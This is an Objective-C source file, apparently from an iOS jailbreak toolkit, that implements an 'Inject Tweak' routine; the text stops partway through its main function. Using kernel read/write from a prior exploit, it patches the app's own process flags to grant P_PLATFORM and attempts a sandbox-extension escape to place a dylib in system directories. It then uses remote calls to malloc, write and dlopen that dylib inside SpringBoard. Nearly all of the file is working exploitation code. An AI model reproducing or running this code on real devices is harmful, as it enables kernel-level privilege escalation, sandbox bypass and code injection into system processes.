#import "inject_engine.h"

#import "cyanide_bridge.h"
#import "demo_target.h"
#import "engine_log.h"
#import "krw.h"
#import "krw_private.h"
#import "krw_sandbox.h"
#import "krw_runtime_diag.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"

#import <CommonCrypto/CommonDigest.h>
#import <dispatch/dispatch.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach_time.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/time.h>
#import <time.h>
#import <unistd.h>

static NSDictionary<NSString *, id> *gKRELastInjectStatus = nil;

// proc->p_flag offset for iOS 27.x arm64e.x1 (24B156 / 24A94425).
// Source: TrollStore-Terminus Profiles/24B156.json lara_offsets
// ("off_proc_p_flag": 1108 = 0x454).
static const uint32_t KREProcPFlagOffset = 0x454;
static const uint32_t KREPlatformFlagBit = 0x80000000U;

NSArray<NSString *> *KREInjectVariantNames(void) {
    return @[@"adhoc", @"codesign-adhoc", @"entitled", @"unsigned"];
}

NSString *KREInjectLogPath(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (!docs.length) docs = NSTemporaryDirectory();
    return [docs stringByAppendingPathComponent:@"krw-tweak-inject.log"];
}

static NSString *KREInjectTimestamp(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    struct tm tm;
    localtime_r(&tv.tv_sec, &tm);
    char buffer[64];
    snprintf(buffer, sizeof(buffer), "%04d-%02d-%02d %02d:%02d:%02d.%03d",
             tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday, tm.tm_hour,
             tm.tm_min, tm.tm_sec, (int)(tv.tv_usec / 1000));
    return [NSString stringWithUTF8String:buffer] ?: @"?";
}

static void KREInjectAppendReport(NSString *line) {
    NSString *entry = [NSString stringWithFormat:@"%@ %@\n",
        KREInjectTimestamp(), line ?: @""];
    const char *path = [KREInjectLogPath() fileSystemRepresentation];
    const char *bytes = entry.UTF8String;
    if (!path || !bytes) return;
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    size_t length = strlen(bytes);
    ssize_t written = 0;
    while ((size_t)written < length) {
        ssize_t amount = write(fd, bytes + written, length - (size_t)written);
        if (amount <= 0) break;
        written += amount;
    }
    close(fd);
}

static void KREInjectEmit(KRELogBlock log, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);
static void KREInjectEmit(KRELogBlock log, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (!line) return;
    KRELogFormat(@"[inject] %@", line);
    if (log) log(line);
    KREInjectAppendReport(line);
}

void KREInjectAppendExternal(NSString *line) {
    if (line.length) KREInjectAppendReport(line);
}

static NSString *KREInjectHex64(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

static NSString *KREInjectSHA256(NSData *data) {
    if (!data) return nil;
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *hex = [NSMutableString stringWithCapacity:
        CC_SHA256_DIGEST_LENGTH * 2];
    for (unsigned i = 0; i < CC_SHA256_DIGEST_LENGTH; ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString *KREInjectSHA256OfFile(NSString *path) {
    NSData *data = [NSData dataWithContentsOfFile:path options:
        NSDataReadingMappedIfSafe error:nil];
    return KREInjectSHA256(data);
}

static NSString *KREInjectClassifyDlerror(NSString *text) {
    NSString *lower = text.lowercaseString ?: @"";
    if (!lower.length) return @"empty_dlerror";
    if ([lower containsString:@"code signature"] ||
        [lower containsString:@"csmagic"] ||
        [lower containsString:@"signature invalid"] ||
        [lower containsString:@"invalid signature"]) {
        return @"code_signature_rejected";
    }
    if ([lower containsString:@"no team id"] ||
        [lower containsString:@"team id"]) {
        return @"team_id_rejected";
    }
    if ([lower containsString:@"not signed"] ||
        [lower containsString:@"adhoc"]) {
        return @"unsigned_or_adhoc_rejected";
    }
    if ([lower containsString:@"amfi"]) return @"amfi_rejected";
    if ([lower containsString:@"no such file"] ||
        [lower containsString:@"not found"] ||
        [lower containsString:@"no such process"]) {
        return @"file_missing_or_unreadable";
    }
    if ([lower containsString:@"operation not permitted"] ||
        [lower containsString:@"permission denied"] ||
        [lower containsString:@"sandbox"]) {
        return @"sandbox_or_permission_denied";
    }
    if ([lower containsString:@"library not loaded"] ||
        [lower containsString:@"mach-o"] ||
        [lower containsString:@"malformed"] ||
        [lower containsString:@"not a valid"]) {
        return @"dyld_load_failure";
    }
    return @"other";
}

static BOOL KREEnsureDirectory(NSString *directory, NSString **error) {
    NSFileManager *fm = NSFileManager.defaultManager;
    BOOL isDirectory = NO;
    if ([fm fileExistsAtPath:directory isDirectory:&isDirectory]) {
        if (isDirectory) return YES;
        if (error) *error = [NSString stringWithFormat:
            @"%@ exists but is not a directory", directory];
        return NO;
    }
    NSError *mkdirError = nil;
    if (![fm createDirectoryAtPath:directory withIntermediateDirectories:YES
                        attributes:nil error:&mkdirError]) {
        BOOL nowDirectory = NO;
        if ([fm fileExistsAtPath:directory isDirectory:&nowDirectory] &&
            nowDirectory) return YES;
        if (error) *error = [NSString stringWithFormat:@"mkdir %@: %@",
            directory,
            mkdirError.localizedDescription ?: @"unknown error"];
        return NO;
    }
    return YES;
}

static BOOL KREPlaceDylib(NSString *source, NSString *directory,
                          NSString *fileName, NSString **outPath,
                          NSString **error) {
    NSString *reason = nil;
    if (!KREEnsureDirectory(directory, &reason)) {
        if (error) *error = reason;
        return NO;
    }
    NSString *destination = [directory stringByAppendingPathComponent:fileName];
    NSFileManager *fm = NSFileManager.defaultManager;
    [fm removeItemAtPath:destination error:nil];
    NSError *copyError = nil;
    if (![fm copyItemAtPath:source toPath:destination error:&copyError]) {
        if (error) *error = [NSString stringWithFormat:@"copy to %@: %@",
            destination,
            copyError.localizedDescription ?: @"unknown error"];
        return NO;
    }
    chmod(destination.fileSystemRepresentation, 0644);
    if (access(destination.fileSystemRepresentation, R_OK) != 0) {
        if (error) *error = [NSString stringWithFormat:
            @"%@ is not readable after copy (errno %d %s)", destination,
            errno, strerror(errno)];
        return NO;
    }
    if (outPath) *outPath = destination;
    return YES;
}

static NSArray<NSDictionary<NSString *, id> *> *KRECandidateDirectories(void) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (!docs.length) docs = NSTemporaryDirectory();
    return @[
        @{@"path": [docs stringByAppendingPathComponent:@"krwtweak"],
          @"label": @"app Documents", @"needs_escape": @NO},
        @{@"path": @"/private/var/tmp/krwtweak-poc",
          @"label": @"/private/var/tmp", @"needs_escape": @YES},
        @{@"path": @"/private/var/mobile/Library/Caches/krwtweak-poc",
          @"label": @"/var/mobile/Library/Caches", @"needs_escape": @YES},
        @{@"path": @"/private/var/mobile/Media/krwtweak-poc",
          @"label": @"/var/mobile/Media", @"needs_escape": @YES},
    ];
}

BOOL KREGrantPlatformToSelf(KRELogBlock log, NSString **error) {
    if (error) *error = nil;
    if (!krw_is_ready()) {
        if (error) *error = @"KRW is not initialized; run the exploit first";
        return NO;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        if (error) *error = @"P_PLATFORM grant requires the resolved Duo layout";
        return NO;
    }
    uint64_t proc = 0;
    NSString *resolveError = nil;
    if (!RCDemoResolveProcByPID(getpid(), &proc, &resolveError) || !proc) {
        if (error) *error = [NSString stringWithFormat:
            @"self proc lookup failed: %@", resolveError ?: @"unknown"];
        return NO;
    }
    const uint64_t flagAddress = proc + KREProcPFlagOffset;
    const uint64_t wordAddress = flagAddress & ~UINT64_C(7);
    const unsigned shift = (unsigned)(flagAddress & 7U) * 8U;
    uint64_t word = 0;
    if (krw_kreadbuf(wordAddress, &word, sizeof(word)) != KRWStatusOK) {
        if (error) *error = [NSString stringWithFormat:
            @"p_flag read failed: %@", krw_last_error()];
        return NO;
    }
    uint32_t before = (uint32_t)(word >> shift);
    KREInjectEmit(log, @"P_PLATFORM self proc=0x%016llx p_flag@0x%016llx before=0x%08x",
                  proc, flagAddress, before);
    if (before & KREPlatformFlagBit) {
        KREInjectEmit(log, @"P_PLATFORM already set on this process");
        return YES;
    }
    if ((before & 0x7ff00000U) != 0) {
        NSString *reason = [NSString stringWithFormat:
            @"p_flag sanity check failed at 0x%llx (value 0x%08x); refusing write",
            flagAddress, before];
        if (error) *error = reason;
        KREInjectEmit(log, @"P_PLATFORM refused: %@", reason);
        return NO;
    }
    uint64_t updated = word | ((uint64_t)KREPlatformFlagBit << shift);
    if (krw_kwritebuf(wordAddress, &updated, sizeof(updated)) != KRWStatusOK) {
        if (error) *error = [NSString stringWithFormat:
            @"p_flag write failed: %@", krw_last_error()];
        return NO;
    }
    uint64_t readbackWord = 0;
    if (krw_kreadbuf(wordAddress, &readbackWord, sizeof(readbackWord)) !=
            KRWStatusOK ||
        (uint32_t)(readbackWord >> shift) != (before | KREPlatformFlagBit)) {
        if (error) *error = [NSString stringWithFormat:
            @"p_flag readback mismatch (got 0x%08x)",
            (uint32_t)(readbackWord >> shift)];
        return NO;
    }
    KREInjectEmit(log, @"P_PLATFORM granted: p_flag 0x%08x -> 0x%08x (readback ok)",
                  before, before | KREPlatformFlagBit);
    return YES;
}

// Runs one dlopen attempt against the active Duo general session. Mutates
// `record` with dlopen_ret / dlerror / classification / success.
static void KREInjectAttemptPath(NSString *path,
                                 NSMutableDictionary<NSString *, id> *record,
                                 KRELogBlock log,
                                 BOOL verifyReadback) {
    KREInjectEmit(log, @"dlopen attempt path=%@", path);
    const char *cpath = path.UTF8String;
    if (!cpath) {
        record[@"dlerror"] = @"path encoding failed";
        record[@"classification"] = @"internal";
        return;
    }
    size_t length = strlen(cpath) + 1;

    // Clear any stale dlerror state before the call.
    uint64_t staleErrorPointer = 0;
    NSError *error = nil;
    (void)krw_duo_general_call_name("dlerror", NULL, &staleErrorPointer, &error);

    uint64_t mallocArgs[8] = {length, 0, 0, 0, 0, 0, 0, 0};
    uint64_t remoteString = 0;
    error = nil;
    if (!krw_duo_general_call_name("malloc", mallocArgs, &remoteString,
                                   &error) || !remoteString) {
        NSString *message = [NSString stringWithFormat:@"malloc failed: %@",
            error.localizedDescription ?: @"returned NULL"];
        record[@"dlerror"] = message;
        record[@"classification"] = @"internal";
        KREInjectEmit(log, @"%@", message);
        return;
    }
    KREInjectEmit(log, @"malloc(%zu) -> %@", length,
                  KREInjectHex64(remoteString));

    error = nil;
    if (!krw_duo_general_write(remoteString, cpath, length, &error)) {
        NSString *message = [NSString stringWithFormat:@"path write failed: %@",
            error.localizedDescription ?: @"unknown"];
        record[@"dlerror"] = message;
        record[@"classification"] = @"internal";
        KREInjectEmit(log, @"%@", message);
        return;
    }
    // Read back the path string to validate the target write/read path.
    char verify[512] = {0};
    if (verifyReadback && length <= sizeof(verify)) {
        NSError *verifyError = nil;
        if (krw_duo_general_read(remoteString, verify, length, &verifyError)) {
            BOOL matches = memcmp(verify, cpath, length) == 0;
            KREInjectEmit(log, @"path write readback=%@",
                          matches ? @"OK" : @"MISMATCH");
            if (!matches) {
                record[@"dlerror"] = @"remote path readback mismatch";
                record[@"classification"] = @"internal";
                uint64_t freeArgs[8] = {remoteString, 0, 0, 0, 0, 0, 0, 0};
                (void)krw_duo_general_call_name("free", freeArgs, NULL, NULL);
                return;
            }
        } else {
            KREInjectEmit(log, @"path write readback skipped: %@",
                          verifyError.localizedDescription ?: @"read failed");
        }
    }

    uint64_t dlArgs[8] = {remoteString, 2 /* RTLD_NOW */, 0, 0, 0, 0, 0, 0};
    uint64_t handle = 0;
    error = nil;
    BOOL callOK = krw_duo_general_call_name("dlopen", dlArgs, &handle, &error);
    record[@"dlopen_ret"] = KREInjectHex64(handle);
    KREInjectEmit(log,
        @"dlopen(path, RTLD_NOW) dispatch=%@ return=%@ error=%@",
        callOK ? @"OK" : @"FAILED", KREInjectHex64(handle),
        error.localizedDescription ?: @"none");

    if (callOK && handle != 0) {
        record[@"success"] = @YES;
        record[@"handle"] = KREInjectHex64(handle);
        KREInjectEmit(log,
            @"dlopen SUCCESS handle=%@ path=%@ (Krwtweak constructor should have run)",
            KREInjectHex64(handle), path);
        uint64_t freeArgs[8] = {remoteString, 0, 0, 0, 0, 0, 0, 0};
        (void)krw_duo_general_call_name("free", freeArgs, NULL, NULL);
        return;
    }

    NSString *dlerrorText = @"";
    if (!callOK) {
        dlerrorText = [NSString stringWithFormat:@"dlopen dispatch failed: %@",
            error.localizedDescription ?: @"unknown"];
        KREInjectEmit(log, @"%@", dlerrorText);
    } else {
        uint64_t errorPointer = 0;
        NSError *dlerrorError = nil;
        if (krw_duo_general_call_name("dlerror", NULL, &errorPointer,
                                      &dlerrorError) && errorPointer) {
            char buffer[1024] = {0};
            size_t got = 0;
            NSError *readError = nil;
            if (krw_duo_general_read_cstring(errorPointer, buffer,
                                             sizeof(buffer), &got,
                                             &readError)) {
                dlerrorText = [NSString stringWithUTF8String:buffer] ?:
                    @"(non-UTF8 dlerror)";
            } else {
                dlerrorText = [NSString stringWithFormat:
                    @"(dlerror string read failed: %@)",
                    readError.localizedDescription ?: @"unknown"];
            }
            KREInjectEmit(log, @"dlerror ptr=%@ len=%zu -> %@",
                          KREInjectHex64(errorPointer), got, dlerrorText);
        } else {
            dlerrorText = [NSString stringWithFormat:
                @"(dlerror returned NULL; callError=%@)",
                dlerrorError.localizedDescription ?: @"none"];
            KREInjectEmit(log, @"%@", dlerrorText);
        }
    }
    record[@"dlerror"] = dlerrorText;
    record[@"classification"] = KREInjectClassifyDlerror(dlerrorText);
    KREInjectEmit(log, @"dlopen FAILED path=%@ classification=%@ dlerror=%@",
                  path, record[@"classification"], dlerrorText);

    uint64_t freeArgs[8] = {remoteString, 0, 0, 0, 0, 0, 0, 0};
    (void)krw_duo_general_call_name("free", freeArgs, NULL, NULL);
}

// Same per-candidate flow as KREInjectAttemptPath, but every remote operation
// goes through the vendored Cyanide beta-7 TaskRop RemoteCall + remote_objc
// bridge (the path proven on this device in Cyanide beta-7 QuickLoader).
static void KREInjectAttemptPathCyanide(
    NSString *path, NSMutableDictionary<NSString *, id> *record,
    KRELogBlock log, BOOL verifyReadback) {
    KREInjectEmit(log, @"dlopen attempt path=%@ backend=cyanide-beta7-taskrop",
                  path);
    NSString *dlError = nil;
    BOOL ok = KRECyanideDlopenPath(path, log, verifyReadback, record, &dlError);
    if (ok) {
        record[@"success"] = @YES;
        return;
    }
    NSString *dlerrorText =
        [record[@"dlerror"] isKindOfClass:NSString.class] ?
            record[@"dlerror"] : (dlError ?: @"dlopen failed");
    record[@"dlerror"] = dlerrorText;
    record[@"classification"] = KREInjectClassifyDlerror(dlerrorText);
    KREInjectEmit(log, @"dlopen FAILED path=%@ classification=%@ dlerror=%@",
                  path, record[@"classification"], dlerrorText);
}

static BOOL KREInjectRunCyanideSession(
    NSMutableArray<NSMutableDictionary<NSString *, id> *> *attempts,
    KRELogBlock log, NSString **error) {
    NSString *initError = nil;
    if (!KRECyanideEnsureRemoteCall(log, &initError)) {
        NSString *message = [NSString stringWithFormat:
            @"Cyanide TaskRop RemoteCall init failed: %@",
            initError ?: @"unknown error"];
        KREInjectEmit(log, @"%@", message);
        if (error) *error = message;
        return NO;
    }
    NSDictionary *status = KRECyanideStatus();
    KREInjectEmit(log,
        @"Cyanide TaskRop RemoteCall READY target_pid=%@ total_calls=%@ candidates=%lu",
        status[@"target_pid"] ?: @"?", status[@"total_calls"] ?: @"?",
        (unsigned long)attempts.count);
    NSUInteger attemptIndex = 0;
    BOOL anySuccess = NO;
    for (NSMutableDictionary<NSString *, id> *record in attempts) {
        NSString *path = record[@"path"];
        if (![path isKindOfClass:NSString.class] || !path.length) continue;
        KREInjectAttemptPathCyanide(path, record, log, attemptIndex == 0);
        attemptIndex++;
        if ([record[@"success"] boolValue]) {
            anySuccess = YES;
            break;
        }
    }
    KREInjectEmit(log,
        @"Cyanide TaskRop session kept open after Inject Tweak (success=%d); use Disconnect / Stop Exploit to destroy_remote_call",
        anySuccess);
    return anySuccess;
}

// Opens the worker I/O + Duo general session, runs every placed candidate
// path through dlopen, then stops the session and cleans up. Returns YES when
// at least one dlopen succeeded.
static BOOL KREInjectRunGeneralSession(
    NSMutableArray<NSMutableDictionary<NSString *, id> *> *attempts,
    KRELogBlock log, NSString **error) {
    __block BOOL anySuccess = NO;
    NSRecursiveLock *workerLock = KREDuoWorkerLock();
    [workerLock lock];
    @try {
        RCDuoWorkerIOPrepareLocalToken();
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            RCDuoWorkerIOServer();
        });
        usleep(150000);

        RCDuoWorkerIO io = {.fd = -1};
        NSError *ioError = nil;
        if (!RCDuoWorkerIOConnect(&io, NULL, &ioError)) {
            if (error) *error = [NSString stringWithFormat:
                @"worker connect failed: %@",
                ioError.localizedDescription ?: @"unknown error"];
            return NO;
        }
        if (!krw_duo_attach_worker_io(&io, &ioError)) {
            if (error) *error = [NSString stringWithFormat:
                @"worker attach failed: %@",
                ioError.localizedDescription ?: @"unknown error"];
            if (!krw_duo_worker_io_quarantined()) {
                RCDuoWorkerIOQuiesce(&io, NULL);
                RCDuoWorkerIOClose(&io);
            }
            return NO;
        }

        __block BOOL started = NO;
        __block NSError *startError = nil;
        dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            started = krw_duo_general_session_start(^(NSString *line) {
                if ([line containsString:@"general-session:call:"] ||
                    [line containsString:@"GENERAL"] ||
                    [line containsString:@"FAIL"] ||
                    [line containsString:@"CLEANUP"] ||
                    [line containsString:@"PASS"] ||
                    [line containsString:@"TARGET"] ||
                    [line containsString:@"INJECT"] ||
                    [line containsString:@"HANDLER"] ||
                    [line containsString:@"RESTORE"]) {
                    KREInjectEmit(log, @"[duo] %@", line);
                }
            }, &startError);
            dispatch_semaphore_signal(semaphore);
        });
        BOOL waitOK = dispatch_semaphore_wait(semaphore,
            dispatch_time(DISPATCH_TIME_NOW, 240LL * NSEC_PER_SEC)) == 0;
        if (!waitOK || !started) {
            if (!waitOK) {
                KREInjectEmit(log,
                    @"general session start timed out after 240s (a session thread may still be pending)");
                if (error) *error = @"Duo general session start timed out";
            } else {
                KREInjectEmit(log, @"general session start failed: %@",
                    startError.localizedDescription ?: @"unknown error");
                if (error) *error = [NSString stringWithFormat:
                    @"Duo general session start failed: %@",
                    startError.localizedDescription ?: @"unknown error"];
            }
            if (started) krw_duo_general_session_stop();
            krw_duo_detach_worker_io();
            if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
                RCDuoWorkerIOQuiesce(&io, NULL);
                RCDuoWorkerIOClose(&io);
            }
            return NO;
        }

        KREInjectEmit(log,
            @"Duo general session READY target_pid=%d generation=%llu candidates=%lu",
            krw_duo_general_session_pid(),
            krw_duo_general_session_generation(),
            (unsigned long)attempts.count);

        NSUInteger attemptIndex = 0;
        for (NSMutableDictionary<NSString *, id> *record in attempts) {
            NSString *path = record[@"path"];
            if (![path isKindOfClass:NSString.class] || !path.length) continue;
            KREInjectAttemptPath(path, record, log, attemptIndex == 0);
            attemptIndex++;
            if ([record[@"success"] boolValue]) {
                anySuccess = YES;
                break;
            }
        }

        krw_duo_general_session_stop();
        KREInjectEmit(log, @"Duo general session stopped (success=%d)",
                      anySuccess);
        krw_duo_detach_worker_io();
        if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
            RCDuoWorkerIOQuiesce(&io, NULL);
            RCDuoWorkerIOClose(&io);
        }
        if (krw_duo_worker_io_quarantined()) {
            NSString *message =
                @"RemoteCall retained unsafe kernel state; keep this app open and reboot before retrying";
            KREInjectEmit(log, @"QUARANTINED: %@", message);
            if (error) *error = message;
            return NO;
        }
        return anySuccess;
    } @finally {
        [workerLock unlock];
    }
}

NSDictionary<NSString *, id> *KREInjectTweak(NSString *variant,
                                             BOOL allowSandboxEscape,
                                             BOOL grantPlatform,
                                             KRELogBlock log,
                                             NSString **error) {
    if (error) *error = nil;
    if (!log) log = ^(NSString *line) {};
    NSString *chosenVariant = variant.length ? variant : @"adhoc";
    KREInjectEmit(log,
        @"=== Inject Tweak begin: variant=%@ sandbox_escape=%d grant_platform=%d ===",
        chosenVariant, allowSandboxEscape, grantPlatform);

    // Runtime diagnostics first, so every log (including PAC failures under
    // LiveContainer) shows process architecture, wrapper detection and the
    // raw PACIA self-test values.
    NSDictionary<NSString *, id> *runtimeDiagnostics = KRERuntimeDiagnostics();
    NSArray<NSString *> *runtimeLines =
        KRERuntimeDiagnosticsLines(runtimeDiagnostics);
    for (NSString *line in runtimeLines) {
        KREInjectEmit(log, @"%@", line);
    }

    if (krw_duo_worker_io_quarantined()) {
        NSString *reason =
            @"a previous RemoteCall retained unsafe kernel state; reboot is required";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }
    if (!krw_is_ready()) {
        NSString *reason = @"KRW is not initialized; run the exploit first";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        NSString *reason = @"injection requires the resolved 42-bit Duo layout";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }
    if (!krw_uses_socket_carrier()) {
        NSString *reason = @"injection requires the active socket carrier";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }
    if (!krw_duo_remotecall_milestone_is_supported()) {
        NSString *reason = @"Duo RemoteCall is not supported on this layout";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }

    // PACIA is a NOP in non-PAC processes (e.g. a guest IPA running inside
    // ZContainer / LiveContainer's LiveProcess extension). The Duo remote
    // call path now handles this with the same NO_PTRAUTH conversion path
    // Cyanide TaskRop uses (JOP disable on SpringBoard's thread + raw
    // pc/lr), so this is only a warning, not a fatal error.
    NSString *pacFailure = KRERuntimePacFailureMessage(runtimeDiagnostics);
    BOOL pacFallback = pacFailure.length > 0;
    NSDictionary<NSString *, id> *pacInfo = runtimeDiagnostics[@"pac"];
    if (pacFallback) {
        KREInjectEmit(log,
            @"PACIA unavailable locally (pac_present=%@ signed=%@): continuing with NO_PTRAUTH conversion path (Cyanide TaskRop-style JOP disable + raw pc/lr); note: %@",
            pacInfo[@"pac_present"] ?: @"?",
            pacInfo[@"signed"] ?: @"?", pacFailure);
    } else {
        KREInjectEmit(log,
            @"PAC self-test PASS: input=%@ signed=%@ pac_present=%@",
            pacInfo[@"input"] ?: @"?",
            pacInfo[@"signed"] ?: @"?",
            pacInfo[@"pac_present"] ?: @"?");
    }

    pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
    if (springBoardPID <= 1) {
        NSString *reason = @"could not find SpringBoard PID";
        if (error) *error = reason;
        KREInjectEmit(log, @"refused: %@", reason);
        return nil;
    }
    KREInjectEmit(log, @"target SpringBoard pid=%d (games are never targeted)",
                  springBoardPID);

    NSString *resourceName = [NSString stringWithFormat:@"Krwtweak-%@",
                                                       chosenVariant];
    NSString *source = [[NSBundle mainBundle] pathForResource:resourceName
                                                       ofType:@"dylib"
                                                  inDirectory:@"Krwtweak"];
    if (!source.length) {
        NSString *bundleDir = [[NSBundle mainBundle] pathForResource:@"Krwtweak"
                                                              ofType:nil];
        NSArray<NSString *> *entries = bundleDir.length ?
            [[NSFileManager defaultManager] contentsOfDirectoryAtPath:bundleDir
                                                               error:nil] :
            nil;
        NSString *message = [NSString stringWithFormat:
            @"bundled %@.dylib not found (bundle entries: %@)",
            resourceName, entries.count ? [entries componentsJoinedByString:@", "] : @"none"];
        if (error) *error = message;
        KREInjectEmit(log, @"refused: %@", message);
        return nil;
    }
    NSString *sourceSHA = KREInjectSHA256OfFile(source);
    struct stat sourceStat = {0};
    stat(source.fileSystemRepresentation, &sourceStat);
    KREInjectEmit(log,
        @"payload %@ (size=%lld sha256=%@) variant=%@",
        source, (long long)sourceStat.st_size, sourceSHA ?: @"?", chosenVariant);

    // Re-consume sandbox tokens cached by an earlier run in this boot.
    KRESandboxConsumeCachedTokens(^(NSString *line) {
        KRELogFormat(@"[inject] %@", line);
    });

    NSString *fileName = [resourceName stringByAppendingString:@".dylib"];
    NSMutableArray<NSMutableDictionary<NSString *, id> *> *attempts =
        [NSMutableArray array];
    NSMutableArray<NSDictionary<NSString *, id> *> *placeFailures =
        [NSMutableArray array];
    BOOL sandboxEscapeAttempted = NO;
    BOOL sandboxEscapeSucceeded = KRESandboxTokenActive();
    NSString *lastPlaceError = nil;

    for (NSDictionary<NSString *, id> *candidate in KRECandidateDirectories()) {
        NSString *directory = candidate[@"path"];
        NSString *label = candidate[@"label"];
        NSString *placedPath = nil;
        NSString *reason = nil;
        BOOL placed = KREPlaceDylib(source, directory, fileName, &placedPath,
                                    &reason);
        if (!placed && [candidate[@"needs_escape"] boolValue] &&
            allowSandboxEscape && !sandboxEscapeAttempted) {
            sandboxEscapeAttempted = YES;
            KREInjectEmit(log,
                @"placement in %@ failed (%@); attempting Vesper zero-length sandbox extension escape",
                label, reason ?: @"unknown");
            NSString *sandboxError = nil;
            NSArray<NSString *> *issued = KRESandboxEscape(
                @[@"/private/var/tmp",
                  @"/private/var/mobile/Library/Caches",
                  @"/private/var/mobile/Media"],
                ^(NSString *line) {
                    KRELogFormat(@"[inject] %@", line);
                    KREInjectAppendReport(line);
                }, &sandboxError);
            sandboxEscapeSucceeded = KRESandboxTokenActive();
            KREInjectEmit(log,
                @"sandbox escape result: active=%d issued=%lu error=%@ status=%@",
                sandboxEscapeSucceeded, (unsigned long)issued.count,
                sandboxError ?: @"none", KRESandboxStatus());
            if (sandboxEscapeSucceeded) {
                reason = nil;
                placed = KREPlaceDylib(source, directory, fileName,
                                       &placedPath, &reason);
            }
        }
        if (placed && placedPath.length) {
            NSData *data = [NSData dataWithContentsOfFile:placedPath options:
                NSDataReadingMappedIfSafe error:nil];
            KREInjectEmit(log,
                @"placed [%@] -> %@ size=%lu sha256=%@ readable=1",
                label, placedPath, (unsigned long)data.length,
                KREInjectSHA256(data) ?: @"?");
            [attempts addObject:[@{
                @"path": placedPath,
                @"label": label,
                @"placed": @YES,
                @"size": @(data.length),
                @"sha256": KREInjectSHA256(data) ?: @"",
                @"dlopen_ret": @"",
                @"dlerror": @"",
                @"classification": @"",
                @"success": @NO,
            } mutableCopy]];
        } else {
            lastPlaceError = reason ?: @"unknown error";
            KREInjectEmit(log, @"not placed [%@] dir=%@ reason=%@", label,
                          directory, lastPlaceError);
            [placeFailures addObject:@{
                @"label": label,
                @"directory": directory,
                @"error": lastPlaceError,
            }];
        }
    }

    // Optional experimental P_PLATFORM grant on this app process.
    BOOL platformGranted = NO;
    NSString *platformError = nil;
    if (grantPlatform) {
        platformGranted = KREGrantPlatformToSelf(log, &platformError);
        if (!platformGranted) {
            KREInjectEmit(log, @"P_PLATFORM grant failed: %@",
                          platformError ?: @"unknown error");
        }
    }

    if (attempts.count == 0) {
        NSString *message = [NSString stringWithFormat:
            @"could not place %@ in any candidate directory (last error: %@; sandbox escape attempted=%d active=%d)",
            fileName, lastPlaceError ?: @"unknown", sandboxEscapeAttempted,
            KRESandboxTokenActive()];
        if (error) *error = message;
        KREInjectEmit(log, @"FAILED: %@", message);
        NSDictionary *result = @{
            @"success": @NO,
            @"backend": @"cyanide-beta7-taskrop",
            @"variant": chosenVariant,
            @"springboard_pid": @(springBoardPID),
            @"source": source,
            @"source_sha256": sourceSHA ?: @"",
            @"sandbox_escape_attempted": @(sandboxEscapeAttempted),
            @"sandbox_escape_succeeded": @(sandboxEscapeSucceeded),
            @"sandbox_token_active": @(KRESandboxTokenActive()),
            @"platform_granted": @(platformGranted),
            @"pac_failure": @NO,
            @"pac_fallback": @(pacFallback),
            @"message": message,
            @"runtime": runtimeDiagnostics,
            @"runtime_lines": runtimeLines,
            @"attempts": @[],
            @"place_failures": placeFailures,
            @"error": message,
            @"log_path": KREInjectLogPath(),
        };
        gKRELastInjectStatus = result;
        return result;
    }

    NSString *sessionError = nil;
    BOOL anySuccess = KREInjectRunCyanideSession(attempts, log, &sessionError);

    BOOL successFound = NO;
    for (NSDictionary *record in attempts) {
        if ([record[@"success"] boolValue]) {
            successFound = YES;
            break;
        }
    }
    anySuccess = successFound;
    NSString *finalError = nil;
    if (!anySuccess) {
        finalError = sessionError ?: @"dlopen failed for every candidate path (see attempts[].dlerror)";
        if (error) *error = finalError;
    }
    KREInjectEmit(log,
        @"=== Inject Tweak end: success=%d attempts=%lu platform_granted=%d ===",
        anySuccess, (unsigned long)attempts.count, platformGranted);

    NSMutableDictionary *result = [@{
        @"success": @(anySuccess),
        @"backend": @"cyanide-beta7-taskrop",
        @"variant": chosenVariant,
        @"springboard_pid": @(springBoardPID),
        @"source": source,
        @"source_sha256": sourceSHA ?: @"",
        @"sandbox_escape_attempted": @(sandboxEscapeAttempted),
        @"sandbox_escape_succeeded": @(sandboxEscapeSucceeded),
        @"sandbox_token_active": @(KRESandboxTokenActive()),
        @"platform_granted": @(platformGranted),
        @"pac_failure": @NO,
        @"pac_fallback": @(pacFallback),
        @"runtime": runtimeDiagnostics,
        @"runtime_lines": runtimeLines,
        @"attempts": attempts,
        @"place_failures": placeFailures,
        @"log_path": KREInjectLogPath(),
    } mutableCopy];
    if (sessionError) result[@"error"] = sessionError;
    else if (finalError) result[@"error"] = finalError;
    gKRELastInjectStatus = [result copy];
